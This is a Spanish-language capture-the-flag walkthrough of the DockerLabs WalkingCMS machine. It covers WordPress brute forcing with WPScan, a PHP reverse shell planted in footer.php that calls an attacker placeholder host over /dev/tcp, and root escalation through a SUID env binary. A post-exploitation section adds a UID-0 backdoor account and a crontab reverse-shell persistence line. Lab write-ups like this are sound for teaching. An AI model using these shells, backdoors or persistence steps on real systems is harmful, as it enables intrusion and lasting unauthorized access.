# 🚀 Explotación de Máquina WalkingCMS (DOCKERLABS)

![Nivel: Fácil-Medio](https://img.shields.io/badge/Nivel-Fácil--Medio-green) ![Tema: WordPress + SUID Privilege Escalation](https://img.shields.io/badge/Tema-WordPress%20%2B%20SUID%20Privilege%20Escalation-blue)

## **Descripción**
Pentest completo de la máquina **WalkingCMS** de DOCKERLABS, comprometiendo un sitio WordPress mediante fuerza bruta y escalando privilegios mediante abuso de binario SUID.

**Tiempo estimado**: 45-60 minutos  
**Dificultad**: Fácil-Medio  
**Sistema operativo**: Linux

## **Índice**
1. [Reconocimiento](#reconocimiento)
2. [Configuración de DNS](#configuración-de-dns)
3. [Enumeración Web](#enumeración-web)
4. [Ataque a WordPress](#ataque-a-wordpress)
5. [Reverse Shell](#reverse-shell)
6. [Escalada de Privilegios](#escalada-de-privilegios)
7. [Conclusión](#conclusión)

## **Reconocimiento**

### 1. Escaneo Completo de Puertos
```bash
nmap -p- --open -sS -sC -sV --min-rate 5000 -n -vvv -Pn 172.17.0.2
```

**Resultados**:
- **Puerto 80/tcp**: HTTP - Servicio web (único puerto abierto)

### 2. Análisis Web Inicial
- Página web no carga correctamente en `http://172.17.0.2`
- Inspección de código fuente revela referencia a dominio `w3.org`
- Se detecta posible configuración de virtual host

## **Configuración de DNS**

### 3. Resolución de Virtual Host
```bash
# Agregar entrada al archivo hosts
echo "172.17.0.2 w3.org" | sudo tee -a /etc/hosts

# Verificar resolución
ping -c 1 w3.org
```

## **Enumeración Web**

### 4. Fuzzing de Directorios (DIRECTO A LA IP)
```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt -x php,html,txt
```

**Hallazgos**:
- `/wordpress/` - Instalación de WordPress

### 5. Enumeración de WordPress (DIRECTO A LA IP)
```bash
gobuster dir -u http://172.17.0.2/wordpress -w /usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt
```

**Archivos críticos encontrados**:
- `wp-login.php` - Panel de administración

## **Ataque a WordPress**

### 6. Enumeración con WPScan (DIRECTO A LA IP)
```bash
# Enumerar usuarios y plugins vulnerables
wpscan --url http://172.17.0.2/wordpress/ --enumerate u,vp

# Fuerza bruta de contraseñas
wpscan --url http://172.17.0.2/wordpress/ --passwords /usr/share/wordlists/rockyou.txt --usernames mario
```

**Credenciales comprometidas**:
- **Usuario**: mario
- **Contraseña**: love

### 7. Acceso al Panel de Administración
- URL: `http://172.17.0.2/wordpress/wp-login.php`
- Credenciales: `mario:love`

## **Reverse Shell**

### 8. Inyección de Código mediante Editor de Temas
**Ruta en WordPress**:
```
Apariencia → Editor → footer.php
```

**Código insertado** (Reverse Shell PHP):
```php
<?php
// Reverse shell de PentestMonkey
system("bash -c 'bash -i >& /dev/tcp/TU_IP_ATACANTE/4444 0>&1'");
?>
```

### 9. Activación del Reverse Shell
```bash
# Poner en escucha
nc -nlvp 4444

# Activar el shell accediendo al tema (DIRECTO A LA IP)
curl http://172.17.0.2/wordpress/
```

**Resultado**: Shell como `www-data` obtenida.

## **Escalada de Privilegios**

### 10. Enumeración de Binarios SUID
```bash
find / -perm -4000 2>/dev/null
```

**Hallazgo crítico**:
- `/usr/bin/env` → **Con bit SUID activado**

### 11. Verificación de Permisos
```bash
ls -la /usr/bin/env
# -rwsr-xr-x 1 root root → La 's' indica SUID
```

### 12. Explotación con GTFOBins
```bash
# Ejecutar shell con privilegios de root
/usr/bin/env /bin/sh -p

# Verificación de privilegios
whoami    # root
id        # uid=0(root) gid=0(root) groups=0(root)
```

### 13. Flags del Sistema
```bash
# Buscar y leer flags
find / -name user.txt -o -name root.txt 2>/dev/null | xargs cat
```

## **Post-Explotación**

### 14. Consolidación de Acceso
```bash
# Cambiar contraseña de root
passwd root

# Crear usuario backdoor
useradd -m -s /bin/bash -u 0 -g 0 backdoor
echo "backdoor:password123" | chpasswd

# Establecer persistencia via crontab
(crontab -l 2>/dev/null; echo "* * * * * /bin/bash -c 'bash -i >& /dev/tcp/TU_IP/4445 0>&1'") | crontab -
```

## **Conclusión**

### ⚠️ **Vulnerabilidades Críticas Identificadas**
1. **Contraseña débil** de usuario WordPress (`mario:love`)
2. **Editor de temas habilitado** para usuarios con bajos privilegios
3. **Binario env con SUID** permitiendo escalada directa a root
4. **Falta de hardening** en configuración de permisos SUID

### 🛡️ **Recomendaciones de Seguridad**
- Implementar políticas de contraseñas robustas en WordPress
- Deshabilitar editor de temas para usuarios no administradores
- Revisar y eliminar bits SUID innecesarios del sistema
- Implementar WAF (Web Application Firewall) para WordPress
- Monitorear cambios en archivos de temas WordPress

### 🔧 **Técnicas Aplicadas**
1. **Virtual Host Discovery** y configuración DNS
2. **Fuzzing de directorios** con Gobuster
3. **Fuerza bruta WordPress** con WPScan
4. **Inyección de código** via editor de temas
5. **Abuso de binarios SUID** para escalada de privilegios

---

**Herramientas Utilizadas**:
- `nmap` - Escaneo de puertos
- `gobuster` - Fuzzing de directorios
- `wpscan` - Auditoría de WordPress
- `netcat` - Reverse shells
- `find` - Enumeración de binarios SUID

**Referencias**:
- [WPScan Documentation](https://wpscan.com/wordpress-security-scanner)
- [GTFOBins - env SUID Exploitation](https://gtfobins.github.io/gtfobins/env/#suid)
- [WordPress Security Hardening](https://wordpress.org/support/article/hardening-wordpress/)

**Tags**: `#DOCKERLABS #WalkingCMS #WordPress #WPScan #SUID #env #PrivEsc`

---

## **Lecciones Aprendidas**

### 📋 **Para Pentesters**:
- Los virtual hosts pueden ocultar aplicaciones web críticas
- WordPress con usuarios débiles es un vector común de ataque
- Los binarios SUID básicos del sistema pueden ser explotables

### 🎯 **Para Administradores**:
- Deshabilitar editor de temas en entornos de producción
- Auditar regularmente permisos SUID del sistema
- Implementar autenticación de dos factores en WordPress

## **Comandos Críticos de Explotación**

### Configuración DNS
```bash
echo "172.17.0.2 w3.org" | sudo tee -a /etc/hosts
```

### Fuerza Bruta WordPress
```bash
wpscan --url http://172.17.0.2/wordpress/ --passwords /usr/share/wordlists/rockyou.txt --usernames mario
```

### Reverse Shell
```bash
# Insertar en footer.php via editor de temas
system("bash -c 'bash -i >& /dev/tcp/TU_IP/4444 0>&1'");
```

### Escalada a Root
```bash
/usr/bin/env /bin/sh -p
```

### Búsqueda de Flags
```bash
find / -name user.txt -o -name root.txt 2>/dev/null | xargs cat
```
